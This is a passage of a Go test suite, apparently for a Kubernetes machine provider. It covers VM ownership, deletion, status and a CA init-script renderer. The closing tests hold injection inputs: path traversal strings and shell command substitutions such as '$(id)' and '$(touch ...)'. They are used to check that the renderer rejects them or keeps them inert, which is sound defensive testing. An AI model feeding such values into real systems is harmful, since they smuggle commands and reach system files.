			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{Data: map[string][]byte{"userData": expectedUserData}},
		})
		assertStatusCode(t, err, codes.AlreadyExists)

		d := &vmv1.VirtualMachineDisk{}
		if err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: bootDiskName(machineName)}, d); err != nil {
			t.Fatalf("get foreign disk: %v", err)
		}
		if len(d.OwnerReferences) != 0 {
			t.Errorf("foreign disk must not receive OwnerReference, got %+v", d.OwnerReferences)
		}
	})
}

func TestProvider_DeleteMachine_Ownership(t *testing.T) {
	const (
		machineName = "shared-worker-1"
		ownerUID    = types.UID("uid-owner-1")
		foreignUID  = types.UID("uid-foreign-2")
		vmUID       = types.UID("gdc-vm-uid-1")
	)
	spec := newOwnershipTestSpec(true)

	vmOwnerRef := []metav1.OwnerReference{{
		APIVersion: vmv1.SchemeGroupVersion.String(),
		Kind:       "VirtualMachine",
		Name:       machineName,
		UID:        vmUID,
	}}

	assertExists := func(t *testing.T, c client.Client, obj client.Object, name string, wantExists bool) {
		t.Helper()
		err := c.Get(context.Background(), types.NamespacedName{Namespace: spec.Project, Name: name}, obj)
		if wantExists && err != nil {
			t.Errorf("expected %T %q to still exist, got err=%v", obj, name, err)
		}
		if !wantExists && !apierrors.IsNotFound(err) {
			t.Errorf("expected %T %q to be deleted (NotFound), got err=%v", obj, name, err)
		}
	}

	t.Run("deletes owned VM and sidecars matching machine-uid", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      bootDiskName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), false)
	})

	t.Run("deletes legacy unlabelled VM matching spec.Labels and owner-referenced sidecars while sparing unowned sidecar", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels:    maps.Clone(spec.Labels),
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            bootDiskName(machineName),
					Namespace:       spec.Project,
					OwnerReferences: vmOwnerRef,
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            userDataSecretName(machineName),
					Namespace:       spec.Project,
					OwnerReferences: vmOwnerRef,
				},
			},
			// Unowned secret without label or OwnerReference must NOT be deleted.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), true)
	})

	t.Run("orphan deletion with empty machine UID deletes owned VM matching spec.Labels and sidecars", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels: map[string]string{
						machineUIDLabel:                  "old-deleted-machine-uid",
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            bootDiskName(machineName),
					Namespace:       spec.Project,
					Labels:          map[string]string{machineUIDLabel: "old-deleted-machine-uid"},
					OwnerReferences: vmOwnerRef,
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: "old-deleted-machine-uid"},
				},
			},
			// Foreign secret belonging to a different machine UID must be spared.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine: &v1alpha1.Machine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName}, // empty UID as constructed by MCM safety controller
				Spec:       v1alpha1.MachineSpec{ProviderID: machineName},
			},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("orphan DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), true)
	})

	t.Run("refuses to delete foreign VM owned by different machine-uid and cleans only own partial sidecar", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels: map[string]string{
						machineUIDLabel:                  string(foreignUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            bootDiskName(machineName),
					Namespace:       spec.Project,
					Labels:          map[string]string{machineUIDLabel: string(foreignUID)},
					OwnerReferences: vmOwnerRef,
				},
			},
			// Partial secret created by caller before CreateMachine failed on the colliding VM.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			// Foreign unlabelled secret must remain intact.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		assertStatusCode(t, err, codes.NotFound)

		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, true)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), false)
	})

	t.Run("bound machine deletes its VM even when the ownership label is missing or stale", func(t *testing.T) {
		legacySidecars := func(project string) []client.Object {
			return []client.Object{
				&vmv1.VirtualMachineDisk{ObjectMeta: metav1.ObjectMeta{Name: bootDiskName(machineName), Namespace: project, OwnerReferences: vmOwnerRef}},
				&corev1.Secret{ObjectMeta: metav1.ObjectMeta{Name: userDataSecretName(machineName), Namespace: project, OwnerReferences: vmOwnerRef}},
			}
		}
		staleLabel := map[string]string{machineUIDLabel: "uid-before-migration"}
		migratedSidecars := func(project string) []client.Object {
			return []client.Object{
				&vmv1.VirtualMachineDisk{ObjectMeta: metav1.ObjectMeta{Name: bootDiskName(machineName), Namespace: project, Labels: staleLabel, OwnerReferences: vmOwnerRef}},
				&corev1.Secret{ObjectMeta: metav1.ObjectMeta{Name: userDataSecretName(machineName), Namespace: project, Labels: staleLabel, OwnerReferences: vmOwnerRef}},
				&corev1.Secret{ObjectMeta: metav1.ObjectMeta{Name: caInitScriptSecretName(machineName), Namespace: project, Labels: staleLabel, OwnerReferences: vmOwnerRef}},
			}
		}
		for _, tc := range []struct {
			name       string
			specLabels map[string]string
			vmLabels   map[string]string
			sidecars   []client.Object
		}{
			{
				// Gardener re-creates Machine objects with new UIDs when a shoot's control plane is
				// migrated. The VM and the sidecars created together with it still carry the old UID.
				name:       "stale ownership label after control-plane migration",
				specLabels: spec.Labels,
				vmLabels: map[string]string{
					machineUIDLabel:                  "uid-before-migration",
					"kubernetes.io/cluster/shoot--a": "1",
					"worker-pool":                    "pool-1",
				},
				sidecars: migratedSidecars(spec.Project),
			},
			{
				// providerSpec.labels changed in place after an older provider version created the VM.
				name:       "VM without ownership label whose class labels changed since creation",
				specLabels: spec.Labels,
				vmLabels:   map[string]string{"worker-pool": "pool-0"},
				sidecars:   legacySidecars(spec.Project),
			},
			{
				name:       "VM without ownership label and class without labels",
				specLabels: nil,
				vmLabels:   map[string]string{"cluster": "shoot-a"},
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				s := spec
				s.Labels = tc.specLabels
				objs := append([]client.Object{&vmv1.VirtualMachine{
					ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: s.Project, UID: vmUID, Labels: tc.vmLabels},
				}}, tc.sidecars...)
				c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(objs...).Build()
				p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

				_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID},
						Spec:       v1alpha1.MachineSpec{ProviderID: machineName},
					},
					MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, s)},
					Secret:       &corev1.Secret{},
				})
				if err != nil {
					t.Fatalf("DeleteMachine() error = %v", err)
				}
				assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
				// Sidecars created by older versions only carry an owner reference to the VM, and
				// sidecars created before a control-plane migration carry the VM's stale label next
				// to it. Both are deleted together with the VM.
				for _, obj := range tc.sidecars {
					assertExists(t, c, obj.DeepCopyObject().(client.Object), obj.GetName(), false)
				}
			})
		}
	})

	t.Run("bound machine with a stale VM label spares sidecars that were not created with its VM", func(t *testing.T) {
		const staleUID = "uid-before-migration"
		vm := &vmv1.VirtualMachine{
			ObjectMeta: metav1.ObjectMeta{
				Name:      machineName,
				Namespace: spec.Project,
				UID:       vmUID,
				Labels:    map[string]string{machineUIDLabel: staleUID},
			},
		}
		for _, tc := range []struct {
			name    string
			sidecar client.Object
		}{
			{
				name:    "stale label without owner reference",
				sidecar: &vmv1.VirtualMachineDisk{ObjectMeta: metav1.ObjectMeta{Name: bootDiskName(machineName), Namespace: spec.Project, Labels: map[string]string{machineUIDLabel: staleUID}}},
			},
			{
				name:    "foreign label with owner reference",
				sidecar: &corev1.Secret{ObjectMeta: metav1.ObjectMeta{Name: userDataSecretName(machineName), Namespace: spec.Project, Labels: map[string]string{machineUIDLabel: string(foreignUID)}, OwnerReferences: vmOwnerRef}},
			},
			{
				name: "stale label with owner reference to another VM",
				sidecar: &corev1.Secret{ObjectMeta: metav1.ObjectMeta{Name: caInitScriptSecretName(machineName), Namespace: spec.Project, Labels: map[string]string{machineUIDLabel: staleUID}, OwnerReferences: []metav1.OwnerReference{{
					APIVersion: vmv1.SchemeGroupVersion.String(),
					Kind:       "VirtualMachine",
					Name:       machineName,
					UID:        "gdc-vm-uid-other",
				}}}},
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(vm.DeepCopy(), tc.sidecar.DeepCopyObject().(client.Object)).Build()
				p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

				_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID},
						Spec:       v1alpha1.MachineSpec{ProviderID: machineName},
					},
					MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
					Secret:       &corev1.Secret{},
				})
				if err != nil {
					t.Fatalf("DeleteMachine() error = %v", err)
				}
				assertExists(t, c, &vmv1.VirtualMachine{}, machineName, false)
				assertExists(t, c, tc.sidecar.DeepCopyObject().(client.Object), tc.sidecar.GetName(), true)
			})
		}
	})

	t.Run("refuses to delete unbound or orphan VM with mismatched spec.Labels or empty spec.Labels", func(t *testing.T) {
		for _, tc := range []struct {
			name       string
			specLabels map[string]string
			vmLabels   map[string]string
			machineUID types.UID
			providerID string
		}{
			{
				name:       "mismatched spec.Labels",
				specLabels: map[string]string{"cluster": "shoot-a"},
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: ownerUID,
			},
			{
				name:       "empty spec.Labels",
				specLabels: nil,
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: ownerUID,
			},
			{
				// The orphan safety controller passes a Machine with an empty UID and providerID = VM name.
				name:       "orphan collector machine with mismatched spec.Labels",
				specLabels: map[string]string{"cluster": "shoot-a"},
				vmLabels:   map[string]string{"cluster": "shoot-b", machineUIDLabel: string(foreignUID)},
				machineUID: "",
				providerID: machineName,
			},
			{
				name:       "orphan collector machine with mismatched spec.Labels and no ownership label",
				specLabels: map[string]string{"cluster": "shoot-a"},
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: "",
				providerID: machineName,
			},
			{
				name:       "orphan collector machine with empty spec.Labels",
				specLabels: nil,
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: "",
				providerID: machineName,
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				s := spec
				s.Labels = tc.specLabels
				c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
					&vmv1.VirtualMachine{
						ObjectMeta: metav1.ObjectMeta{
							Name:      machineName,
							Namespace: s.Project,
							UID:       vmUID,
							Labels:    tc.vmLabels,
						},
					},
				).Build()
				p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

				_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: tc.machineUID},
						Spec:       v1alpha1.MachineSpec{ProviderID: tc.providerID},
					},
					MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, s)},
					Secret:       &corev1.Secret{},
				})
				assertStatusCode(t, err, codes.NotFound)
				assertExists(t, c, &vmv1.VirtualMachine{}, machineName, true)
			})
		}
	})

	t.Run("when VM is NotFound, deletes only sidecars carrying matching machine-uid", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      bootDiskName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), true)
	})

	t.Run("when VM is NotFound and machine UID is empty, leaves all sidecars untouched", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      bootDiskName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), true)
	})
}

func TestProvider_GetMachineStatus(t *testing.T) {
	const (
		machineName = "status-worker-1"
		ownerUID    = types.UID("uid-status-owner")
		foreignUID  = types.UID("uid-status-foreign")
	)
	spec := newOwnershipTestSpec(false)
	now := metav1.Now()

	labelsWithUID := func(uid types.UID) map[string]string {
		labels := maps.Clone(spec.Labels)
		labels[machineUIDLabel] = string(uid)
		return labels
	}
	unboundMachine := func() *v1alpha1.Machine {
		return &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}}
	}
	boundMachine := func() *v1alpha1.Machine {
		return &v1alpha1.Machine{
			ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID},
			Spec:       v1alpha1.MachineSpec{ProviderID: machineName},
		}
	}
	deletingMachine := func() *v1alpha1.Machine {
		return &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID, DeletionTimestamp: &now}}
	}
	statusOK := &driver.GetMachineStatusResponse{
		ProviderID: machineName,
		NodeName:   machineName,
	}

	tests := []struct {
		name     string
		initObjs []client.Object
		machine  *v1alpha1.Machine
		rawSpec  []byte
		want     *driver.GetMachineStatusResponse
		wantCode codes.Code
	}{
		{
			// MCM then calls CreateMachine, which verifies the existing VM before reusing it.
			name: "unbound Machine gets NotFound even when an owned VM exists",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: labelsWithUID(ownerUID)},
				Status:     vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine:  unboundMachine(),
			wantCode: codes.NotFound,
		},
		{
			name: "unbound Machine gets NotFound even when a foreign VM exists",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: labelsWithUID(foreignUID)},
				Status:     vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine:  unboundMachine(),
			wantCode: codes.NotFound,
		},
		{
			name:     "bound Machine gets NotFound when its VM does not exist",
			machine:  boundMachine(),
			wantCode: codes.NotFound,
		},
		{
			name: "returns status for bound Machine with owned VM",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: labelsWithUID(ownerUID)},
				Status:     vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine: boundMachine(),
			want:    statusOK,
		},
		{
			name: "recognizes VM without ownership label when Machine already has ProviderID",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: maps.Clone(spec.Labels)},
				Status:     vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine: boundMachine(),
			want:    statusOK,
		},
		{
			// Gardener re-creates Machine objects with new UIDs when a shoot's control plane is migrated.
			name: "recognizes VM with stale ownership label for bound Machine after control-plane migration",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: labelsWithUID("uid-before-migration")},
				Status:     vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine: boundMachine(),
			want:    statusOK,
		},
		{
			name: "recognizes VM without ownership label during deletion when spec.Labels match",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: maps.Clone(spec.Labels)},
			}},
			machine: deletingMachine(),
			want:    statusOK,
		},
		{
			name: "returns NotFound for foreign VM during deletion so MCM does not wedge",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: map[string]string{machineUIDLabel: string(foreignUID)}},
			}},
			machine:  deletingMachine(),
			wantCode: codes.NotFound,
		},
		{
			name: "returns Aborted when bound Machine's VM is terminating",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:              machineName,
					Namespace:         spec.Project,
					DeletionTimestamp: &now,
					Finalizers:        []string{"test/hold"},
					Labels:            labelsWithUID(ownerUID),
				},
			}},
			machine:  boundMachine(),
			wantCode: codes.Aborted,
		},
		{
			name: "returns ResourceExhausted when bound Machine's VM is Unschedulable",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: labelsWithUID(ownerUID)},
				Status: vmv1.VirtualMachineStatus{
					State:   vmv1.VirtualMachineStateUnschedulable,
					Reason:  "InsufficientCPU",
					Message: "not enough CPU",
				},
			}},
			machine:  boundMachine(),
			wantCode: codes.ResourceExhausted,
		},
		{
			name: "returns status for Unschedulable owned VM during deletion",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, Namespace: spec.Project, Labels: labelsWithUID(ownerUID)},
				Status:     vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateUnschedulable},
			}},
			machine: deletingMachine(),
			want:    statusOK,
		},
		{
			name:     "returns InvalidArgument on malformed MachineClass",
			machine:  unboundMachine(),
			rawSpec:  []byte(`{invalid-json`),
			wantCode: codes.InvalidArgument,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(tt.initObjs...).Build()
			p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

			raw := mustMarshalSpec(t, spec)
			if tt.rawSpec != nil {
				raw = runtime.RawExtension{Raw: tt.rawSpec}
			}

			got, err := p.GetMachineStatus(context.Background(), &driver.GetMachineStatusRequest{
				Machine:      tt.machine,
				MachineClass: &v1alpha1.MachineClass{ProviderSpec: raw},
				Secret:       &corev1.Secret{},
			})
			if tt.wantCode != 0 {
				assertStatusCode(t, err, tt.wantCode)
				return
			}
			if err != nil {
				t.Fatalf("GetMachineStatus() unexpected error = %v", err)
			}
			if !reflect.DeepEqual(got, tt.want) {
				t.Errorf("GetMachineStatus() = %+v, want %+v", got, tt.want)
			}
		})
	}
}

func TestProvider_ListMachines_RequiresLabels(t *testing.T) {
	for _, raw := range []string{`{"project":"fake-ns-1"}`, `{"project":"fake-ns-1","labels":{}}`} {
		t.Run(raw, func(t *testing.T) {
			spi := &mock.FakeSPI{
				KubeClient: k8sfake.NewClientBuilder().
					WithScheme(scheme()).
					WithObjects(&vmv1.VirtualMachine{ObjectMeta: metav1.ObjectMeta{Name: "unrelated-vm", Namespace: "fake-ns-1"}}).
					Build(),
			}
			p := &Provider{SPI: spi}
			got, err := p.ListMachines(context.TODO(), &driver.ListMachinesRequest{
				MachineClass: &v1alpha1.MachineClass{
					ObjectMeta:   metav1.ObjectMeta{Name: "label-less"},
					ProviderSpec: runtime.RawExtension{Raw: []byte(raw)},
				},
			})
			if got != nil {
				t.Errorf("Provider.ListMachines() = %v, want no response", got)
			}
			machineErr, ok := status.FromError(err)
			if err == nil || !ok || machineErr.Code() != codes.InvalidArgument {
				t.Fatalf("Provider.ListMachines() error = %v, want InvalidArgument", err)
			}
		})
	}
}

func TestProvider_CreateMachine_RejectsRegistryPathTraversal(t *testing.T) {
	c := k8sfake.NewClientBuilder().WithScheme(scheme()).Build()
	p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}
	raw, err := json.Marshal(api.ProviderSpec{Project: "fake-ns-1", RegistryURL: "../../../etc/ssl/certs", CAData: "ZmFrZS1jZXJ0"})
	if err != nil {
		t.Fatalf("failed to marshal provider spec: %v", err)
	}

	_, err = p.CreateMachine(context.TODO(), &driver.CreateMachineRequest{
		Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: "fake-machine-1"}},
		MachineClass: &v1alpha1.MachineClass{ObjectMeta: metav1.ObjectMeta{Name: "fake-class"}, ProviderSpec: runtime.RawExtension{Raw: raw}},
		Secret:       &corev1.Secret{Data: map[string][]byte{"userData": []byte("fake-bootstrap-content")}},
	})
	machineErr, ok := status.FromError(err)
	if err == nil || !ok || machineErr.Code() != codes.InvalidArgument {
		t.Fatalf("Provider.CreateMachine() error = %v, want InvalidArgument", err)
	}

	secrets := &corev1.SecretList{}
	if err := c.List(context.TODO(), secrets); err != nil {
		t.Fatalf("failed to list secrets: %v", err)
	}
	if len(secrets.Items) != 0 {
		t.Errorf("expected no secrets to be created, got %d", len(secrets.Items))
	}
}

func TestRenderCAInitScript(t *testing.T) {
	const caData = "ZmFrZS1jZXJ0" // base64 of "fake-cert"

	t.Run("renders quoted values", func(t *testing.T) {
		got, err := renderCAInitScript("10.200.9.2:10443", caData)
		if err != nil {
			t.Fatalf("renderCAInitScript() error = %v", err)
		}
		want := `#!/bin/bash
export REGISTRY='10.200.9.2:10443'
export CADATA='ZmFrZS1jZXJ0'
mkdir -p "/etc/containerd/certs.d/${REGISTRY}"
echo "${CADATA}" | openssl base64 -A -d > "/etc/containerd/certs.d/${REGISTRY}/ca.crt"`
		if got != want {
			t.Errorf("renderCAInitScript() =\n%s\nwant\n%s", got, want)
		}
	})

	t.Run("trims the registry and canonicalizes the CA data", func(t *testing.T) {
		got, err := renderCAInitScript(" registry.example.com \n", "ZmFr\nZS1j\nZXJ0\n")
		if err != nil {
			t.Fatalf("renderCAInitScript() error = %v", err)
		}
		for _, want := range []string{"export REGISTRY='registry.example.com'\n", "export CADATA='ZmFrZS1jZXJ0'\n"} {
			if !strings.Contains(got, want) {
				t.Errorf("renderCAInitScript() =\n%s\nwant it to contain %q", got, want)
			}
		}
	})

	t.Run("rejects path traversal and invalid CA data", func(t *testing.T) {
		for _, tt := range []struct{ registry, caData string }{
			{"../../../etc/ssl/certs", caData},
			{"registry.example.com/../../x", caData},
			{"registry.example.com", "not base64!"},
			{"registry.example.com", "$(id)"},
		} {
			if _, err := renderCAInitScript(tt.registry, tt.caData); err == nil {
				t.Errorf("renderCAInitScript(%q, %q) expected an error", tt.registry, tt.caData)
			}
		}
	})

	t.Run("shell metacharacters stay inert when the script runs", func(t *testing.T) {
		bash, err := exec.LookPath("bash")
		if err != nil {
			t.Skip("bash is not available")
		}
		if _, err := exec.LookPath("openssl"); err != nil {
			t.Skip("openssl is not available")
		}
		dir := t.TempDir()
		marker := filepath.Join(dir, "marker")
		certsDir := filepath.Join(dir, "certs.d")
		for _, registry := range []string{
			"registry.example.com:443",
			"registry.example.com$(touch " + marker + ")",
